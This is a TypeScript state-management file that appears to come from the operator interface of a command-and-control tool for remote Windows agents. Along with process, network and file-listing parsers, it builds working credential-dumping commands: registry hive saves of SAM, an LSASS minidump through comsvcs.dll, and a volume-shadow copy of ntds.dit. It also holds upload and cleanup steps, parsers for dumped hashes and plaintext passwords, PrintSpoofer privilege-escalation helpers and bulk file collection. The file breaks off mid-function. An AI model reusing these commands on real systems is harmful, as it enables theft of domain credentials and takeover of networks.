import { create } from "zustand";
import { persist, createJSONStorage } from "zustand/middleware";
import { idbStorage } from "../lib/idbStorage";

export interface ProcessEntry {
  name: string;
  pid: string;
  sessionName: string;
  mem: string;
  user: string;
}

export interface ProcessResult {
  agentId: string;
  agentLabel: string;
  entries: ProcessEntry[];
  raw: string;
  timestamp: string;
}

export interface NetstatEntry {
  proto: string;
  localAddress: string;
  foreignAddress: string;
  state: string;
  pid: string;
}

export interface NetstatResult {
  agentId: string;
  agentLabel: string;
  entries: NetstatEntry[];
  raw: string;
  timestamp: string;
}

export interface ServiceEntry {
  name: string;
  displayName: string;
  state: string;
  pid: string;
  pathName: string;
}

export interface ScheduledTaskEntry {
  taskName: string;
  status: string;
  nextRun: string;
  command: string;
  runAsUser: string;
}

export interface ScheduledTaskResult {
  agentId: string;
  agentLabel: string;
  entries: ScheduledTaskEntry[];
  raw: string;
  timestamp: string;
}

export interface ServiceResult {
  agentId: string;
  agentLabel: string;
  entries: ServiceEntry[];
  raw: string;
  timestamp: string;
}

export interface FileEntry {
  name: string;
  isDir: boolean;
  size: number | null;
  lastModified: string;
  mode: string;
}

export interface DriveEntry {
  name: string;
  used: number | null;
  free: number | null;
}

export interface DirListing {
  entries: FileEntry[];
  timestamp: string;
}

export interface FileBrowserState {
  currentPath: string;
  cache: Record<string, DirListing>;
  drives: DriveEntry[] | null;
  pendingPath: string | null;
  error: string | null;
}

export interface PrivilegeEntry {
  name: string;
  description: string;
  state: string;
}

export interface PrivilegeResult {
  agentId: string;
  agentLabel: string;
  entries: PrivilegeEntry[];
  raw: string;
  timestamp: string;
}

export interface SamHashEntry {
  username: string;
  rid: string;
  lmHash: string;
  ntHash: string;
}

export interface Dcc2Entry {
  domain: string;
  username: string;
  hash: string;
}

export interface LsaSecretValue {
  label: string;
  value: string;
}

export interface LsaSecretEntry {
  name: string;
  type: "dpapi" | "nlkm" | "machine_account" | "service" | "default_password" | "other";
  values: LsaSecretValue[];
}

export interface SamDumpResult {
  agentId: string;
  agentLabel: string;
  entries: SamHashEntry[];
  dcc2Entries: Dcc2Entry[];
  lsaSecrets: LsaSecretEntry[];
  raw: string;
  timestamp: string;
}

// ── SAM dump helpers ─────────────────────────────────────────────────

export const SAM_DUMP_MARKER = ".samdump-";

export function samDumpTabId(agentId: string): string {
  return `samdump:${agentId}`;
}

/** Generate a random temp path for a registry hive save. */
export function generateSamTempPath(hive: string, tempDir = "C:\\Windows\\Temp"): string {
  const hex = Array.from({ length: 8 }, () => Math.floor(Math.random() * 16).toString(16)).join("");
  const base = tempDir.replace(/\\+$/, "");
  return `${base}\\${hex}${SAM_DUMP_MARKER}${hive}.tmp`;
}

export function buildRegSaveCommand(hive: string, tempPath: string): string {
  return `reg save HKLM\\${hive} ${tempPath} /y`;
}

export function buildCleanupCommand(tempPath: string): string {
  return `Remove-Item -Path '${tempPath}' -Force`;
}

/** True if the op is a download for a SAM dump hive file (not a normal file download). */
export function isSamDumpDownload(op: string): boolean {
  return op.startsWith(DOWNLOAD_OP_PREFIX) && op.includes(SAM_DUMP_MARKER);
}

/** Build an __upload__ command for a SAM dump hive temp file. */
export function buildSamUploadCommand(tempPath: string): string {
  return `__upload__ ${tempPath}`;
}

/** True if the op is an __upload__ for a SAM dump hive file. */
export function isSamDumpUpload(op: string): boolean {
  return op.startsWith("__upload__ ") && op.includes(SAM_DUMP_MARKER);
}

/** Extract the uploaded filename (basename) from a SAM dump temp path. */
export function samDumpUploadedFilename(tempPath: string): string {
  const parts = tempPath.replace(/\//g, "\\").split("\\");
  return parts[parts.length - 1];
}

/** True if the op is a cleanup Remove-Item for a SAM dump temp file. */
export function isSamDumpCleanup(op: string): boolean {
  return op.startsWith("Remove-Item -Path '") && op.includes(SAM_DUMP_MARKER);
}

/** True if the op is a reg save for a SAM dump hive. */
export function isSamDumpRegSave(op: string): boolean {
  return op.startsWith("reg save HKLM\\") && op.includes(SAM_DUMP_MARKER);
}

/**
 * Parse impacket-secretsdump output into SAM hash entries.
 * Matches lines like: Administrator:500:aad3b...:::
 */
export function parseSecretsDump(raw: string): SamHashEntry[] {
  const entries: SamHashEntry[] = [];
  const lines = raw.split(/\r?\n/);
  for (const line of lines) {
    const match = line.match(/^([^:]+):(\d+):([a-f0-9]{32}):([a-f0-9]{32}):::/);
    if (match) {
      entries.push({
        username: match[1],
        rid: match[2],
        lmHash: match[3],
        ntHash: match[4],
      });
    }
  }
  return entries;
}

/**
 * Parse impacket-secretsdump output for DCC2 cached domain credentials.
 * Matches lines like: NORTH.SEVENKINGDOMS.LOCAL/robb.stark:$DCC2$10240#robb.stark#f19bfb9b10ba923f2e28b733e5dd1405
 */
export function parseDcc2(raw: string): Dcc2Entry[] {
  const entries: Dcc2Entry[] = [];
  const lines = raw.split(/\r?\n/);
  for (const line of lines) {
    const match = line.match(/^([^/]+)\/([^:]+):(\$DCC2\$\d+#[^#]+#[a-f0-9]+)/);
    if (match) {
      entries.push({
        domain: match[1],
        username: match[2],
        hash: match[3],
      });
    }
  }
  return entries;
}

/**
 * Parse impacket-secretsdump LSA Secrets section.
 * Relies on [*] headers in combined stdout+stderr output to identify secret types.
 * Parses: DPAPI_SYSTEM, NL$KM, $MACHINE.ACC, _SC_* services, DefaultPassword, and others.
 */
export function parseLsaSecrets(raw: string): LsaSecretEntry[] {
  const lines = raw.split(/\r?\n/);
  const secrets: LsaSecretEntry[] = [];

  // Find "[*] Dumping LSA Secrets" to mark the start of the LSA section
  let lsaStart = -1;
  for (let i = 0; i < lines.length; i++) {
    if (lines[i].includes("Dumping LSA Secrets")) {
      lsaStart = i + 1;
      break;
    }
  }
  if (lsaStart < 0) return secrets;

  // Collect [*] sections within the LSA region
  // Each [*] SecretName header starts a new secret, lines until next [*] are values
  const headerRe = /^\[\*\]\s+(.+?)\s*$/;
  let currentName: string | null = null;
  let currentLines: string[] = [];

  function flushSecret() {
    if (!currentName) return;
    const name = currentName.trim();
    const upper = name.toUpperCase();
    const valueLines = currentLines.filter((l) => l.trim() !== "");

    if (upper.startsWith("DPAPI_SYSTEM")) {
      const values: LsaSecretValue[] = [];
      for (const vl of valueLines) {
        const mk = vl.match(/^dpapi_machinekey:(0x[a-f0-9]+)/i);
        if (mk) { values.push({ label: "Machine Key", value: mk[1] }); continue; }
        const uk = vl.match(/^dpapi_userkey:(0x[a-f0-9]+)/i);
        if (uk) { values.push({ label: "User Key", value: uk[1] }); continue; }
      }
      if (values.length > 0) secrets.push({ name, type: "dpapi", values });
    } else if (upper === "NL$KM") {
      // Look for the clean NL$KM:hex line, skip hex dump lines
      for (const vl of valueLines) {
        const m = vl.match(/^NL\$KM:([a-f0-9]+)/i);
        if (m) {
          secrets.push({ name, type: "nlkm", values: [{ label: "Key", value: m[1] }] });
          break;
        }
      }
    } else if (upper.startsWith("$MACHINE.ACC")) {
      const values: LsaSecretValue[] = [];
      for (const vl of valueLines) {
        // DOMAIN\MACHINE$:lmhash:nthash::: (remote) or $MACHINE.ACC: lmhash:nthash (local)
        const ntlm = vl.match(/^(.+?):([a-f0-9]{32}):([a-f0-9]{32}):::\s*$/);
        if (ntlm) { values.push({ label: "NTLM", value: `${ntlm[2]}:${ntlm[3]}` }); continue; }
        const local = vl.match(/^\$MACHINE\.ACC:\s*([a-f0-9]{32}):([a-f0-9]{32})\s*$/);
        if (local) { values.push({ label: "NTLM", value: `${local[1]}:${local[2]}` }); continue; }
        // plain_password_hex
        const plain = vl.match(/:plain_password_hex:([a-f0-9]+)\s*$/);
        if (plain) { values.push({ label: "Plain (hex)", value: plain[1] }); continue; }
        // Kerberos keys: name:cipher:hex
        const kerb = vl.match(/:((aes256|aes128|des)-[a-z0-9-]+):([a-f0-9]+)\s*$/);
        if (kerb) { values.push({ label: kerb[1], value: kerb[3] }); continue; }
      }
      if (values.length > 0) secrets.push({ name, type: "machine_account", values });
    } else if (upper.startsWith("_SC_")) {
      // Service account: line is "account:password" or "(Unknown User):password"
      const serviceName = name.startsWith("_SC_") ? name.slice(4) : name;
      for (const vl of valueLines) {
        const sep = vl.indexOf(":");
        if (sep > 0) {
          secrets.push({
            name: serviceName,
            type: "service",
            values: [
              { label: "Account", value: vl.substring(0, sep) },
              { label: "Password", value: vl.substring(sep + 1) },
            ],
          });
          break;
        }
      }
    } else if (upper.startsWith("DEFAULTPASSWORD")) {
      for (const vl of valueLines) {
        const sep = vl.indexOf(":");
        if (sep > 0) {
          secrets.push({
            name: "DefaultPassword",
            type: "default_password",
            values: [
              { label: "Account", value: vl.substring(0, sep) },
              { label: "Password", value: vl.substring(sep + 1) },
            ],
          });
          break;
        }
      }
    } else if (upper.startsWith("CLEANING UP") || upper.startsWith("STOPPING SERVICE") || upper.startsWith("DUMPING")) {
      // Not a secret — skip metadata headers
    } else {
      // Unknown secret — raw hex or other format
      const allValues = valueLines.join("\n").trim();
      if (allValues) {
        secrets.push({ name, type: "other", values: [{ label: "Value", value: allValues }] });
      }
    }
  }

  for (let i = lsaStart; i < lines.length; i++) {
    const line = lines[i];
    const hm = line.match(headerRe);
    if (hm) {
      flushSecret();
      const headerName = hm[1];
      // Stop at "Cleaning up" — end of LSA section
      if (headerName.startsWith("Cleaning up")) {
        currentName = null;
        currentLines = [];
        break;
      }
      currentName = headerName;
      currentLines = [];
    } else if (currentName) {
      currentLines.push(line);
    }
  }
  flushSecret();

  return secrets;
}

// ── LSASS dump helpers ──────────────────────────────────────────────

export const LSASS_DUMP_MARKER = ".lsassdump-";

export const DEFAULT_LSASS_DUMP_CMD =
  "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump {PID} {PATH} full";

/** Generate a random temp path for the LSASS minidump. */
export function generateLsassTempPath(tempDir = "C:\\Windows\\Temp"): string {
  const hex = Array.from({ length: 8 }, () =>
    Math.floor(Math.random() * 16).toString(16),
  ).join("");
  const base = tempDir.replace(/\\+$/, "");
  return `${base}\\${hex}${LSASS_DUMP_MARKER}lsass.dmp`;
}

/** True only for LSASS dump internal plumbing (upload + cleanup), not the dump command itself. */
export function isLsassDumpOp(op: string): boolean {
  return (op.startsWith("__upload__ ") || op.startsWith("Remove-Item -Path '") || op.includes("[IO.Compression.GZipStream]")) && op.includes(LSASS_DUMP_MARKER);
}

/** Build PowerShell command to gzip-compress a file, retrying until the file lock is released. */
export function buildGzipCommand(srcPath: string, gzPath: string): string {
  return `for($i=0;$i -lt 30;$i++){try{$s=[IO.File]::Open('${srcPath}','Open','Read','Read');break}catch{Start-Sleep -Seconds 1}};if(!$s){throw 'Could not open dump after 30s'};$d=[IO.File]::Create('${gzPath}');$g=New-Object IO.Compression.GZipStream($d,[IO.Compression.CompressionMode]::Compress);$s.CopyTo($g);$g.Close();$d.Close();$s.Close()`;
}

export function lsassGzPath(dumpPath: string): string {
  return dumpPath.replace(/\.dmp$/, ".gz");
}

export function buildLsassUploadCommand(tempPath: string): string {
  return `__upload__ ${tempPath}`;
}

export function lsassDumpUploadedFilename(tempPath: string): string {
  const parts = tempPath.replace(/\//g, "\\").split("\\");
  return parts[parts.length - 1];
}

/* eslint-disable @typescript-eslint/no-explicit-any */

/**
 * Convert pypykatz JSON output into the same SamDumpResult shape
 * so it can be displayed in SamDumpPanel.
 */
export function parsePypykatzJson(
  data: Record<string, any>,
  agentId: string,
  agentLabel: string,
): SamDumpResult {
  const entries: SamHashEntry[] = [];
  const lsaSecrets: LsaSecretEntry[] = [];
  const seen = new Set<string>();

  const sessions: Record<string, any> = data.logon_sessions ?? {};
  for (const luid of Object.keys(sessions)) {
    const s = sessions[luid];
    if (!s || typeof s !== "object") continue;
    const sessionUser = s.username ?? "";
    const sessionDomain = s.domainname ?? "";

    // MSV (NTLM hashes)
    for (const msv of s.msv_creds ?? []) {
      const nt: string = msv.NThash ?? "";
      const lm: string = msv.LMHash ?? "";
      const user: string = msv.username ?? sessionUser;
      const domain: string = msv.domainname ?? sessionDomain;
      if (!nt && !lm) continue;
      const key = `${domain}\\${user}:${nt}`;
      if (seen.has(key)) continue;
      seen.add(key);
      entries.push({
        username: domain ? `${domain}\\${user}` : user,
        rid: luid,
        lmHash: lm || "aad3b435b51404eeaad3b435b51404ee",
        ntHash: nt,
      });
    }

    // WDigest (plaintext passwords)
    for (const wd of s.wdigest_creds ?? []) {
      const pw: string = wd.password ?? "";
      if (!pw) continue;
      const user: string = wd.username ?? sessionUser;
      const domain: string = wd.domainname ?? sessionDomain;
      const key = `wdigest:${domain}\\${user}:${pw}`;
      if (seen.has(key)) continue;
      seen.add(key);
      lsaSecrets.push({
        name: domain ? `${domain}\\${user}` : user,
        type: "service",
        values: [
          { label: "Type", value: "WDigest" },
          { label: "Password", value: pw },
        ],
      });
    }

    // Kerberos
    for (const krb of s.kerberos_creds ?? []) {
      const pw: string = krb.password ?? "";
      const user: string = krb.username ?? sessionUser;
      const domain: string = krb.domainname ?? sessionDomain;
      const vals: LsaSecretValue[] = [{ label: "Type", value: "Kerberos" }];
      if (pw) vals.push({ label: "Password", value: pw });
      if (krb.aes256) vals.push({ label: "AES256", value: krb.aes256 });
      if (krb.aes128) vals.push({ label: "AES128", value: krb.aes128 });
      if (vals.length <= 1) continue;
      const key = `kerberos:${domain}\\${user}:${pw}:${krb.aes256 ?? ""}`;
      if (seen.has(key)) continue;
      seen.add(key);
      lsaSecrets.push({
        name: domain ? `${domain}\\${user}` : user,
        type: "service",
        values: vals,
      });
    }

    // TsPkg — pypykatz swaps username/domainname (known bug #32)
    for (const ts of s.tspkg_creds ?? []) {
      const pw: string = ts.password ?? "";
      if (!pw) continue;
      const user: string = ts.domainname ?? sessionUser;
      const domain: string = ts.username ?? sessionDomain;
      const key = `tspkg:${domain}\\${user}:${pw}`;
      if (seen.has(key)) continue;
      seen.add(key);
      lsaSecrets.push({
        name: domain ? `${domain}\\${user}` : user,
        type: "service",
        values: [
          { label: "Type", value: "TsPkg" },
          { label: "Password", value: pw },
        ],
      });
    }

    // SSP
    for (const ssp of s.ssp_creds ?? []) {
      const pw: string = ssp.password ?? "";
      if (!pw) continue;
      const user: string = ssp.username ?? sessionUser;
      const domain: string = ssp.domainname ?? sessionDomain;
      const key = `ssp:${domain}\\${user}:${pw}`;
      if (seen.has(key)) continue;
      seen.add(key);
      lsaSecrets.push({
        name: domain ? `${domain}\\${user}` : user,
        type: "service",
        values: [
          { label: "Type", value: "SSP" },
          { label: "Password", value: pw },
        ],
      });
    }

    // LiveSSP
    for (const live of s.livessp_creds ?? []) {
      const pw: string = live.password ?? "";
      if (!pw) continue;
      const user: string = live.username ?? sessionUser;
      const domain: string = live.domainname ?? sessionDomain;
      const key = `livessp:${domain}\\${user}:${pw}`;
      if (seen.has(key)) continue;
      seen.add(key);
      lsaSecrets.push({
        name: domain ? `${domain}\\${user}` : user,
        type: "service",
        values: [
          { label: "Type", value: "LiveSSP" },
          { label: "Password", value: pw },
        ],
      });
    }

    // DPAPI masterkeys
    for (const dpapi of s.dpapi_creds ?? []) {
      const mk: string = dpapi.masterkey ?? "";
      if (!mk) continue;
      lsaSecrets.push({
        name: `DPAPI ${dpapi.key_guid ?? ""}`.trim(),
        type: "dpapi",
        values: [
          { label: "Masterkey", value: mk },
          ...(dpapi.sha1_masterkey ? [{ label: "SHA1", value: dpapi.sha1_masterkey }] : []),
        ],
      });
    }
  }

  return {
    agentId,
    agentLabel,
    entries,
    dcc2Entries: [],
    lsaSecrets,
    raw: JSON.stringify(data, null, 2),
    timestamp: new Date().toISOString(),
  };
}

/* eslint-enable @typescript-eslint/no-explicit-any */

// ── NTDS dump helpers ───────────────────────────────────────────────

export const NTDS_DUMP_MARKER = ".ntdsdump-";

export const NTDS_REGPATH_CMD =
  "(Get-ItemProperty 'HKLM:\\SYSTEM\\CurrentControlSet\\Services\\NTDS\\Parameters' -Name 'DSA Database file' -ErrorAction Stop).'DSA Database file'";

export const DEFAULT_NTDS_DUMP_CMD =
  "$ErrorActionPreference='Stop';$vol='{NTDS_PATH}'.Substring(0,2);$rel='{NTDS_PATH}'.Substring(2);$s=(vssadmin create shadow /for=$vol 2>&1|Out-String);if($s -notmatch 'successfully created'){throw \"VSS shadow creation failed: $s\"};$m=($s|Select-String 'Volume Name:\\s*(.+)');if(!$m){throw \"Could not parse shadow volume from VSS output\"};$d=$m.Matches[0].Groups[1].Value.Trim();[IO.File]::Copy(\"$d$rel\",'{NTDS}',$true);[IO.File]::Copy(\"$d\\Windows\\System32\\config\\SYSTEM\",'{SYSTEM}',$true);try{$sid=($s|Select-String 'Shadow Copy ID:\\s*(\\{[^}]+\\})');if($sid){vssadmin delete shadows /shadow=$($sid.Matches[0].Groups[1].Value) /quiet 2>&1|Out-Null}}catch{};'OK'";

export function generateNtdsTempPaths(tempDir = "C:\\Windows\\Temp"): { ntds: string; system: string } {
  const hex = Array.from({ length: 8 }, () =>
    Math.floor(Math.random() * 16).toString(16),
  ).join("");
  const base = tempDir.replace(/\\+$/, "");
  return {
    ntds: `${base}\\${hex}${NTDS_DUMP_MARKER}ntds.dit`,
    system: `${base}\\${hex}${NTDS_DUMP_MARKER}SYSTEM`,
  };
}

export function isNtdsDumpOp(op: string): boolean {
  return (op.startsWith("__upload__ ") || op.startsWith("Remove-Item -Path '") || op.includes("[IO.Compression.GZipStream]")) && op.includes(NTDS_DUMP_MARKER);
}

export function ntdsGzPath(filePath: string): string {
  return filePath + ".gz";
}

// ── PrintSpoofer privesc helpers ─────────────────────────────────────

export const PRIVESC_MARKER = ".privesc-";

/** True if the op is internal privesc plumbing (IEX loaders, pipe server, trigger, upload, cleanup). */
export function isPrivescOp(op: string): boolean {
  return (
    op.includes(PRIVESC_MARKER) ||
    op.includes("PrintSpooferLocal") ||
    op.includes("SpoolSample")
  );
}

/** Generate a random pipe name for PrintSpoofer. */
export function generatePrivescPipeName(): string {
  const hex = Array.from({ length: 8 }, () =>
    Math.floor(Math.random() * 16).toString(16),
  ).join("");
  return `\\\\.\\pipe\\${hex}\\pipe\\spoolss`;
}

// ── Snaffler types and helpers ───────────────────────────────────────

export interface SnafflerFindingEntry {
  path: string;
  triage: string;
  triageLevel: number;
  ruleName: string;
  match: string;
  context: string;
  size: number;
}

export interface SnafflerResult {
  scanId: string;
  agentId: string;
  agentLabel: string;
  entries: SnafflerFindingEntry[];
  timestamp: string;
  scanPath: string;
  scanDepth: number | null;
  scanning: boolean;
}

export const SNAFFLER_OP_MARKER = "# .snaffler\n";

export function snafflerTabId(scanId: string): string {
  return `snaffler:${scanId}`;
}

export function isSnafflerOp(op: string): boolean {
  return op.startsWith(SNAFFLER_OP_MARKER);
}

export function buildSnafflerListCommand(rootPath: string, depth: number | null): string {
  const depthFlag = depth != null ? ` -Depth ${depth}` : "";
  return `${SNAFFLER_OP_MARKER}Get-ChildItem -Path '${rootPath}' -Recurse${depthFlag} -File -Force -ErrorAction SilentlyContinue | Select-Object FullName,Length,@{N='MtimeEpoch';E={[int64]([DateTimeOffset]$_.LastWriteTime).ToUnixTimeSeconds()}} | ConvertTo-Csv -NoTypeInformation`;
}

export function buildSnafflerReadCommand(paths: string[]): string {
  // Build a PowerShell script that reads each file as base64, skipping failures
  const reads = paths.map((p) => {
    const e = p.replace(/'/g, "''");
    return `try{$r+=@{path='${e}';b=[Convert]::ToBase64String([IO.File]::ReadAllBytes('${e}'))}}catch{}`;
  });
  return `${SNAFFLER_OP_MARKER}$r=@();${reads.join(";")}; $r | ConvertTo-Json -Compress`;
}

/**
 * Parse CSV output from Get-ChildItem ... | Select FullName,Length,MtimeEpoch | ConvertTo-Csv
 * Returns {path, size, mtime}[] for /snaffler/check (mtime is Unix epoch seconds)
 */
export function parseSnafflerFileList(raw: string): { path: string; size: number; mtime: number }[] {
  const lines = raw.split(/\r?\n/);
  const results: { path: string; size: number; mtime: number }[] = [];

  const headerIdx = lines.findIndex((l) => l.trim().startsWith('"FullName"'));
  if (headerIdx < 0) return results;

  const headers = parseCsvLine(lines[headerIdx].trim());
  const fullNameIdx = headers.indexOf("FullName");
  const lengthIdx = headers.indexOf("Length");
  const mTimeIdx = headers.indexOf("MtimeEpoch");

  if (fullNameIdx < 0) return results;

  for (let i = headerIdx + 1; i < lines.length; i++) {
    const line = lines[i].trim();
    if (!line) continue;
    const fields = parseCsvLine(line);
    const path = fields[fullNameIdx] ?? "";
    if (!path) continue;
    const sizeStr = lengthIdx >= 0 ? fields[lengthIdx] ?? "0" : "0";
    const size = parseInt(sizeStr, 10) || 0;
    const mtimeStr = mTimeIdx >= 0 ? fields[mTimeIdx] ?? "0" : "0";
    const mtime = parseInt(mtimeStr, 10) || 0;
    results.push({ path, size, mtime });
  }
  return results;
}

// "log" is the event log; "proc:<agentId>" / "netstat:<agentId>" / "svc:<agentId>" / "schtask:<agentId>" / "priv:<agentId>" / "files:<agentId>" / "samdump:<agentId>" / "snaffler:<agentId>" are per-agent action tabs
export type ActiveTab = string;

interface ActionTabState {
  activeTab: ActiveTab;
  setActiveTab: (tab: ActiveTab) => void;
  // Per-agent process results, keyed by agentId
  processTabs: Record<string, ProcessResult>;
  addProcessResult: (result: ProcessResult) => void;
  removeProcessTab: (agentId: string) => void;
  clearProcessTabs: () => void;
  // Per-agent netstat results, keyed by agentId
  netstatTabs: Record<string, NetstatResult>;
  addNetstatResult: (result: NetstatResult) => void;
  removeNetstatTab: (agentId: string) => void;
  // Per-agent service results, keyed by agentId
  serviceTabs: Record<string, ServiceResult>;
  addServiceResult: (result: ServiceResult) => void;
  removeServiceTab: (agentId: string) => void;
  // Per-agent scheduled task results, keyed by agentId
  scheduledTaskTabs: Record<string, ScheduledTaskResult>;
  addScheduledTaskResult: (result: ScheduledTaskResult) => void;
  removeScheduledTaskTab: (agentId: string) => void;
  // Per-agent privilege results, keyed by agentId
  privilegeTabs: Record<string, PrivilegeResult>;
  addPrivilegeResult: (result: PrivilegeResult) => void;
  removePrivilegeTab: (agentId: string) => void;
  // Per-agent SAM dump results, keyed by agentId
  samDumpTabs: Record<string, SamDumpResult>;
  addSamDumpResult: (result: SamDumpResult) => void;
  removeSamDumpTab: (agentId: string) => void;
  // Snaffler results, keyed by scanId (multiple scans per agent)
  snafflerTabs: Record<string, SnafflerResult>;
  addSnafflerResult: (result: SnafflerResult) => void;
  removeSnafflerTab: (scanId: string) => void;
  // Per-agent file browser state, keyed by agentId
  fileBrowserTabs: Record<string, FileBrowserState>;
  initFileBrowser: (agentId: string, startPath: string) => void;
  updateFileBrowserListing: (agentId: string, path: string, entries: FileEntry[]) => void;
  updateFileBrowserDrives: (agentId: string, drives: DriveEntry[]) => void;
  setFileBrowserPath: (agentId: string, path: string) => void;
  setFileBrowserPending: (agentId: string, path: string | null) => void;
  setFileBrowserError: (agentId: string, error: string | null) => void;
  removeFileBrowserTab: (agentId: string) => void;
}

export function processTabId(agentId: string): string {
  return `proc:${agentId}`;
}

export function netstatTabId(agentId: string): string {
  return `netstat:${agentId}`;
}

export function serviceTabId(agentId: string): string {
  return `svc:${agentId}`;
}

export function scheduledTaskTabId(agentId: string): string {
  return `schtask:${agentId}`;
}

export function privilegeTabId(agentId: string): string {
  return `priv:${agentId}`;
}

export function fileBrowserTabId(agentId: string): string {
  return `files:${agentId}`;
}

// Build the PowerShell command to list a directory
export function buildLsCommand(path: string): string {
  return `Get-ChildItem -Path '${path}' -Force | Select-Object Mode,Length,LastWriteTime,Name | ConvertTo-Csv -NoTypeInformation`;
}

// Build the PowerShell command to list drives
export function buildDrivesCommand(): string {
  return "Get-PSDrive -PSProvider FileSystem | Select-Object Name,Used,Free | ConvertTo-Csv -NoTypeInformation";
}

// Extract path from a Get-ChildItem op string
export function extractPathFromLsOp(op: string): string | null {
  const match = op.match(/^Get-ChildItem -Path '([^']+)'/);
  return match ? match[1] : null;
}

// Build the PowerShell command to download a file (read + base64 encode)
export const DOWNLOAD_OP_PREFIX = "[Convert]::ToBase64String([IO.File]::ReadAllBytes('";

export function buildDownloadCommand(path: string): string {
  return `[Convert]::ToBase64String([IO.File]::ReadAllBytes('${path}'))`;
}

// Extract path from a download op string
export function extractPathFromDownloadOp(op: string): string | null {
  if (!op.startsWith(DOWNLOAD_OP_PREFIX)) return null;
  const end = op.indexOf("'", DOWNLOAD_OP_PREFIX.length);
  if (end < 0) return null;
  return op.substring(DOWNLOAD_OP_PREFIX.length, end);
}

// Get the filename from a full Windows path (handles both \ and / separators)
export function filenameFromPath(path: string): string {
  const normalized = path.replace(/\//g, "\\");
  const lastSlash = normalized.lastIndexOf("\\");
  return lastSlash >= 0 ? normalized.substring(lastSlash + 1) : normalized;
}

// Build the PowerShell command to upload (write) a file on the agent
export const UPLOAD_OP_PREFIX = "[IO.File]::WriteAllBytes('";
export const UPLOAD_SIZE_WARN_MB = 10;

export function buildUploadCommand(remotePath: string, base64: string): string {
  return `[IO.File]::WriteAllBytes('${remotePath}', [Convert]::FromBase64String('${base64}'))`;
}

export function extractPathFromUploadOp(op: string): string | null {
  if (!op.startsWith(UPLOAD_OP_PREFIX)) return null;
  const end = op.indexOf("'", UPLOAD_OP_PREFIX.length);
  if (end < 0) return null;
  return op.substring(UPLOAD_OP_PREFIX.length, end);
}

// Join Windows path segments
export function joinWindowsPath(base: string, child: string): string {
  if (base.endsWith("\\")) return base + child;
  return base + "\\" + child;
}

// Parse CSV output from Get-ChildItem ... | ConvertTo-Csv
export function parseGetChildItem(raw: string): FileEntry[] {
  const lines = raw.split(/\r?\n/);
  const entries: FileEntry[] = [];

  // Find header line (starts with "Mode" quoted)
  const headerIdx = lines.findIndex((l) => l.trim().startsWith('"Mode"'));
  if (headerIdx < 0) return entries;

  const headers = parseCsvLine(lines[headerIdx].trim());
  const modeIdx = headers.indexOf("Mode");
  const lengthIdx = headers.indexOf("Length");
  const lastWriteIdx = headers.indexOf("LastWriteTime");
  const nameIdx = headers.indexOf("Name");

  if (nameIdx < 0) return entries;

  for (let i = headerIdx + 1; i < lines.length; i++) {
    const line = lines[i].trim();
    if (!line) continue;
    const fields = parseCsvLine(line);
    const name = nameIdx >= 0 ? fields[nameIdx] ?? "" : "";
    if (!name) continue;
    const mode = modeIdx >= 0 ? fields[modeIdx] ?? "" : "";
    const isDir = mode.startsWith("d");
    const lengthStr = lengthIdx >= 0 ? fields[lengthIdx] ?? "" : "";
    const size = lengthStr ? parseInt(lengthStr, 10) : null;
    const lastModified = lastWriteIdx >= 0 ? fields[lastWriteIdx] ?? "" : "";
    entries.push({ name, isDir, size: isNaN(size as number) ? null : size, lastModified, mode });
  }

  // Sort: dirs first, then alphabetical
  entries.sort((a, b) => {
    if (a.isDir !== b.isDir) return a.isDir ? -1 : 1;
    return a.name.localeCompare(b.name, undefined, { sensitivity: "base" });
  });

  return entries;
}

// Parse CSV output from Get-PSDrive -PSProvider FileSystem
export function parseDriveList(raw: string): DriveEntry[] {
  const lines = raw.split(/\r?\n/);
  const entries: DriveEntry[] = [];

  const headerIdx = lines.findIndex((l) => l.trim().startsWith('"Name"'));
  if (headerIdx < 0) return entries;

  const headers = parseCsvLine(lines[headerIdx].trim());
  const nameIdx = headers.indexOf("Name");
  const usedIdx = headers.indexOf("Used");
  const freeIdx = headers.indexOf("Free");

  if (nameIdx < 0) return entries;

  for (let i = headerIdx + 1; i < lines.length; i++) {
    const line = lines[i].trim();
    if (!line) continue;
    const fields = parseCsvLine(line);
    const name = fields[nameIdx] ?? "";
    if (!name) continue;
    const usedStr = usedIdx >= 0 ? fields[usedIdx] ?? "" : "";
    const freeStr = freeIdx >= 0 ? fields[freeIdx] ?? "" : "";
    const used = usedStr ? parseInt(usedStr, 10) : null;
    const free = freeStr ? parseInt(freeStr, 10) : null;
    entries.push({
      name,
      used: isNaN(used as number) ? null : used,
      free: isNaN(free as number) ? null : free,
    });
  }
  return entries;
}

// Parse column boundaries from the separator line (e.g. "======= ======== ====")
function parseColumns(sepLine: string): number[] {
  const cols: number[] = [];
  let i = 0;
  while (i < sepLine.length) {
    if (sepLine[i] === "=") {
      const start = i;
      while (i < sepLine.length && sepLine[i] === "=") i++;
      cols.push(start);
    }
    i++;
  }
  return cols;
}

export function parseTasklist(raw: string): ProcessEntry[] {
  const lines = raw.split(/\r?\n/);
  const entries: ProcessEntry[] = [];

  // Find the separator line to determine column positions
  const sepIdx = lines.findIndex((l) => l.trimEnd().startsWith("==="));
  if (sepIdx < 0) return entries;

  const cols = parseColumns(lines[sepIdx]);
  // Need at least: Image Name, PID, Session Name, Session#, Mem Usage
  if (cols.length < 5) return entries;

  // Column indices: 0=name, 1=pid, 2=session, 3=session#, 4=mem
  // Verbose (/V) adds: 5=status, 6=user, 7=cpu time, 8=window title
  const hasUser = cols.length >= 7;

  for (let i = sepIdx + 1; i < lines.length; i++) {
    const line = lines[i];
    if (!line.trimEnd()) continue;

    const name = line.substring(cols[0], cols[1]).trim();
    const pid = line.substring(cols[1], cols[2]).trim();
    const sessionName = line.substring(cols[2], cols[3]).trim();
    const mem = line.substring(cols[4], hasUser ? cols[5] : undefined).trim();
    const user = hasUser && cols[6] !== undefined
      ? line.substring(cols[6], cols[7] ?? undefined).trim()
      : "";

    if (name && pid) {
      entries.push({ name, pid, sessionName, mem, user });
    }
  }
  return entries;
}

export function parseNetstat(raw: string): NetstatEntry[] {
  const lines = raw.split(/\r?\n/);
  const entries: NetstatEntry[] = [];

  // Find the header line (trimmed line starts with "Proto")
  const headerIdx = lines.findIndex((l) => l.trim().startsWith("Proto"));
  if (headerIdx < 0) return entries;

  for (let i = headerIdx + 1; i < lines.length; i++) {
    const line = lines[i].trim();
    if (!line) continue;

    const tokens = line.split(/\s+/);
    if (tokens.length >= 5) {
      // TCP line: proto, localAddr, foreignAddr, state, pid
      entries.push({
        proto: tokens[0],
        localAddress: tokens[1],
        foreignAddress: tokens[2],
        state: tokens[3],
        pid: tokens[4],
      });
